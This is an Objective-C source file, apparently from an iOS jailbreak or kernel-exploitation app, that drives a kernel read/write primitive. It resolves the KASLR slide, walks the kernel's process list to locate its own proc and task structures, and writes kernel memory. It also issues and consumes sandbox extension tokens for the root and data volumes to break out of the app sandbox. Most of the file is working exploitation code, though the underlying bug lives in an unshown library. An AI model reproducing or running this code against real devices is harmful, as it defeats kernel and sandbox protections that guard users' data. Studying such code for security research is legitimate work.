// Kernel.m - see Kernel.h.
#import "Kernel.h"
#import "krw_ext.h"
#import "sandbox_token.h"
#import <CommonCrypto/CommonDigest.h>
#import <UIKit/UIKit.h>
#include <unistd.h>

extern void app_log(const char *line);
extern int64_t sandbox_extension_consume(const char *token);
static void L(NSString *f, ...) { va_list ap; va_start(ap, f); NSString *s = [[NSString alloc] initWithFormat:f arguments:ap]; va_end(ap); app_log(s.UTF8String); }

static KRWProcessLayout gLayout; static KRWInfo gInfo; static uint64_t gProc, gTask; static int gBulk, gSocket; static double gT0;

uint64_t fc_strip(uint64_t pointer) {
    register uint64_t x0 __asm__("x0") = pointer; __asm__(".long 0xdac147e0" : "+r"(x0));
    return x0;
}
static uint64_t gHeapAnchor;
int fc_kernel_39bit(void) { return (gInfo.kernelBase >> 40) == 0xffffff; }
static int addr_ok(uint64_t a) {
    uint64_t v = a | 0xff00000000000000ull, base = gInfo.kernelBase | 0xff00000000000000ull, heap = gHeapAnchor | 0xff00000000000000ull;
    if (v >= base - 0x4000000ull && v < base + 0x10000000ull) return 1;
    if (fc_kernel_39bit() && gHeapAnchor) return (v > heap ? v - heap : heap - v) < (96ull << 30);
    return v >= 0xfffffe0000000000ull && v < 0xfffffffffffff000ull;
}
int fc_kread(uint64_t address, void *out, uint32_t size) {
    if (!addr_ok(address) || !addr_ok(address + size - 1)) {
        static int said; if (said++ < 4) L(@"[K] read of 0x%llx refused: not an address of kernel memory", address);
        return -1;
    }
    return krw_kreadbuf(address, out, size) == KRWStatusOK ? 0 : -1;
}
static int kptr(uint64_t p) { uint64_t u = p | 0x0f00000000000000ull; return u >= 0xfffffe0000000000ull && u < 0xfffffffffffff000ull; }

int fc_kwrite64(const char *what, uint64_t address, uint64_t value, int live) {
    uint64_t old = 0, now = 0;
    if ((address & 7) || fc_kread(address, &old, 8)) { L(@"[K] %s: cannot read 0x%llx", what, address); return -1; }
    if (old == value) return 0;
    for (int attempt = 0; attempt < 3; attempt++) {
        int s = gSocket ? krw_kwritebuf(address, &value, 8) : !value ? krw_kzero64(address) : value > old ? krw_kmax64(address, value) : krw_kwrite64_exact(address, value);
        if (s != KRWStatusOK) { L(@"[K] %s: store at 0x%llx failed: %@", what, address, krw_last_error()); return -1; }
        if (live) return 0;
        for (int i = 0; i < 40; i++) { if (fc_kread(address, &now, 8)) return -1; if (now == value) return 0; usleep(5000); }
        L(@"[K] %s: 0x%llx reads 0x%llx, wanted 0x%llx (was 0x%llx), attempt %d", what, address, now, value, old, attempt);
        old = now;
    }
    return -1;
}

static uint64_t find_proc(void) {
    uint64_t p = 0; int32_t self = getpid();
    if (fc_kread(gLayout.allproc + gInfo.kernelSlide, &p, 8)) return 0;
    if (kptr(fc_strip(p))) gHeapAnchor = fc_strip(p);
    for (int i = 0; i < 4096 && (p = fc_strip(p)) && kptr(p); i++) {
        uint64_t next = 0; int32_t pid = -1;
        if (fc_kread(p, &next, 8) || fc_kread(p + gLayout.procPidOffset, &pid, 4)) return 0;
        if (pid == self) return p;
        p = next;
    }
    return 0;
}
uint64_t fc_proc(void) { return gProc; }
uint64_t fc_task(void) { return gTask; }

/* Bridge between the KASLR resolver's log callback and app_log. Every line
 * kslide_logf() produces is forwarded, so the resolver's own diagnostics
 * ("cannot parse ...", "wrong build", "cannot derive ...") appear in the
 * app's log instead of being lost to stdout. */
static void kslide_log_bridge(void *context, const char *message) {
    (void)context;
    if (!message) return;
    app_log(message);
}

/* If krw_ext's download step can hand over the expected size and SHA-256 of
 * the exact-build kernelcache, verify the downloaded file here before the
 * resolver parses it. The profile for iPhone14,5 / 24A5424a carries
 * kernel.size = 66486272 and kernel.sha256 = 8c1c6c03... */
static int verify_kernelcache_file(NSString *path,
                                   uint64_t expectedSize,
                                   NSString *expectedSha256) {
    if (expectedSize) {
        NSDictionary *attrs = [NSFileManager.defaultManager attributesOfItemAtPath:path error:nil];
        uint64_t size = [attrs[NSFileSize] unsignedLongLongValue];
        if (size != expectedSize) {
            L(@"[K] kernelcache size mismatch: got %llu, expected %llu",
              size, expectedSize);
            return -1;
        }
    }
    if (expectedSha256.length) {
        NSData *data = [NSData dataWithContentsOfFile:path options:NSDataReadingMappedIfSafe error:nil];
        if (!data) return -1;
        unsigned char digest[CC_SHA256_DIGEST_LENGTH];
        CC_SHA256(data.bytes, (CC_LONG)data.length, digest);
        char hex[65];
        for (int i = 0; i < CC_SHA256_DIGEST_LENGTH; i++)
            snprintf(hex + i * 2, 3, "%02x", digest[i]);
        if (strcasecmp(hex, expectedSha256.UTF8String) != 0) {
            L(@"[K] kernelcache sha256 mismatch: got %s, expected %s",
              hex, expectedSha256.UTF8String);
            return -1;
        }
    }
    return 0;
}

/* Build the expectation from the profile dictionary if the krw_ext layer
 * exposes it. Adjust the accessor names to match krw_ext.h. */
static void kernelcache_expectation_for_build(KSLideKernelcacheExpectation *out) {
    memset(out, 0, sizeof *out);
    NSString *size = krw_ext_profile_value(@"kernel.size");
    NSString *sha = krw_ext_profile_value(@"kernel.sha256");
    if (size.unsignedLongLongValue)
        out->expectedSize = size.unsignedLongLongValue;
    if (sha.length < sizeof out->expectedSha256)
        snprintf(out->expectedSha256, sizeof out->expectedSha256, "%s", sha.UTF8String);
}

int kernel_run(void (*hook)(void)) {
    static NSMutableArray<NSString *> *tail; static dispatch_once_t once; dispatch_once(&once, ^{ tail = [NSMutableArray array]; });
    @synchronized (tail) { [tail removeAllObjects]; }
    BOOL live = [NSProcessInfo.processInfo.arguments containsObject:@"klog"];
    krw_log_block_t logger = ^(NSString *line) {
        if ([line hasPrefix:@"KASLR DISCLOSURE"]) return;
        NSString *text = [NSString stringWithFormat:@"[K] %6.2f %@", CFAbsoluteTimeGetCurrent() - gT0, line];
        if (live) app_log(text.UTF8String); else @synchronized (tail) { [tail addObject:text]; if (tail.count > 30) [tail removeObjectAtIndex:0]; }
    };
    double t0 = CFAbsoluteTimeGetCurrent(); int rc = -1; gT0 = t0;
    UIApplication *app = UIApplication.sharedApplication; __block UIBackgroundTaskIdentifier task = UIBackgroundTaskInvalid;
    task = [app beginBackgroundTaskWithName:@"kernel session" expirationHandler:^{ app_log("[K] background time is over while the kernel session is open"); [app endBackgroundTask:task]; task = UIBackgroundTaskInvalid; }];
    NSUserDefaults *ud = NSUserDefaults.standardUserDefaults; gKRWExtGenericS9 = [ud boolForKey:@"krw.genericS9"];
    /* Hand the KASLR resolver its log bridge. The krw_ext layer installs this
     * as the KSLideLogCallback when it calls kslide_resolve_ex(). */
    krw_ext_set_kaslr_log_callback(kslide_log_bridge, NULL);
    int s = krw_init(logger);
    if (s != KRWStatusOK && !gKRWExtGenericS9 && [krw_last_error() containsString:@"did not reach the pinned post-store failure: loaded=1"]) {
        L(@"[K] the native zero model loaded completely on this device (%@): trying the generic models", krw_last_error());
        gKRWExtGenericS9 = 1; s = krw_init(logger);
        if (s == KRWStatusOK) [ud setBool:YES forKey:@"krw.genericS9"]; else gKRWExtGenericS9 = 0;
    }
    if (s != KRWStatusOK) {
        NSArray *lines; @synchronized (tail) { lines = [tail copy]; } for (NSString *line in lines) app_log(line.UTF8String);
        L(@"[K] RESULT: kernel read/write not available (%d): %@", s, krw_last_error());
        if (task != UIBackgroundTaskInvalid) [app endBackgroundTask:task];
        return -1; }
    gInfo = krw_info(); gSocket = krw_ext_socket_carrier();
    L(@"[K] %.1f s: kernel read/write ready (slide 0x%llx, %s carrier)", CFAbsoluteTimeGetCurrent() - t0, gInfo.kernelSlide, gSocket ? "socket" : "ANE");
    do {
        if (!krw_process_layout(&gLayout)) { L(@"[K] RESULT: no process layout for this kernel (%@)", krw_ext_last_error()); break; }
        NSString *why = nil; NSDictionary<NSString *, NSString *> *tokens = krw_sandbox_issue_tokens(@[@"/private/var", @"/"], logger, &why);
        int used = 0; for (NSString *path in tokens) if (sandbox_extension_consume(tokens[path].UTF8String) >= 0) used++;
        if (!used) { L(@"[K] RESULT: no sandbox extension for the data volume (%@)", why); break; }
        L(@"[K] %.1f s: read-write sandbox extensions: %d", CFAbsoluteTimeGetCurrent() - t0, used);
        if (!gSocket) { if (krw_kread_bulk_session_begin() != KRWStatusOK) { L(@"[K] RESULT: fast kernel reads are not available on this device (%@)", krw_last_error()); break; } gBulk = 1; }
        uint64_t ro = 0, back = 0, task = 0;
        gProc = find_proc();
        if (!gProc || fc_kread(gProc + gLayout.procROOffset, &ro, 8) || fc_kread(fc_strip(ro), &back, 8) || fc_kread(fc_strip(ro) + 8, &task, 8) ||
            ((fc_strip(back) ^ gProc) & 0x00ffffffffffffffull) || !kptr(fc_strip(task))) { L(@"[K] RESULT: own proc / task not found (proc 0x%llx ro 0x%llx task 0x%llx)", gProc, ro, task); }
        else { gTask = fc_strip(task); L(@"[K] %.1f s: proc 0x%llx task 0x%llx", CFAbsoluteTimeGetCurrent() - t0, gProc, gTask); hook(); rc = 0; }
    } while (0);
    if (gBulk) { krw_kread_bulk_session_end(); gBulk = 0; }
    int closed = krw_deinit();
    L(@"[K] %.1f s: kernel session closed (%d)", CFAbsoluteTimeGetCurrent() - t0, closed);
    if (task != UIBackgroundTaskInvalid) [app endBackgroundTask:task];
    return rc;
}

static void selftest_hook(void) {
    static uint8_t a[0x400], b[0x400]; double t0 = CFAbsoluteTimeGetCurrent();
    int bad = fc_kread(gTask & ~0xfull, a, sizeof a) || fc_kread(gTask & ~0xfull, b, sizeof b);
    uint64_t back = 0; if (!bad) memcpy(&back, a + 0, 8);
    L(@"[K] self test: 2 x 0x400 bytes of the own task in %.0f ms (%d qwords differ between the two reads)", (CFAbsoluteTimeGetCurrent() - t0) * 1e3, ({ int d = 0; for (int i = 0; i < 0x400; i += 8) d += memcmp(a + i, b + i, 8) != 0; d; }));
    L(@"[K] RESULT: kernel self test %s (task - proc = 0x%llx)", bad ? "FAILED" : "passed", gTask - gProc);
}
int kernel_selftest(void) { return kernel_run(selftest_hook); }
